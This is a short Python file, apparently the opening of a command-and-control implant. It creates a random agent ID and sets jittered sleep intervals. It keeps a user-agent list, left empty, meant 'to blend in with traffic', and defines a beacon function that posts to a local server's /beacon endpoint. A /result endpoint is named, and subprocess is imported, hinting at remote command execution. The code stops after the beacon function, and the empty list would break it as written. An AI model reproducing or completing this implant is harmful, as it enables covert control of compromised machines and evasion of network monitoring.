import time
import uuid
import random
import requests
import subprocess

SERVER_URL = "http://127.0.0.1:5000"
BEACON_ENDPOINT = "/beacon"
RESULT_ENDPOINT = "/result"
SLEEP_MIN = 10
SLEEP_MAX = 30

AGENT_ID = str(uuid.uuid4())

# Create fake user agents to blend in with traffic
USER_AGENTS = [

]

def beacon():
    headers = {"User-Agent": random.choice(USER_AGENTS)}
    payload = {"id": AGENT_ID}

    try:
        response = requests.post(SERVER_URL + BEACON_ENDPOINT, json=payload, headers=headers)
    except Exception as e:
        print(f"[!] Beacon error: {e}")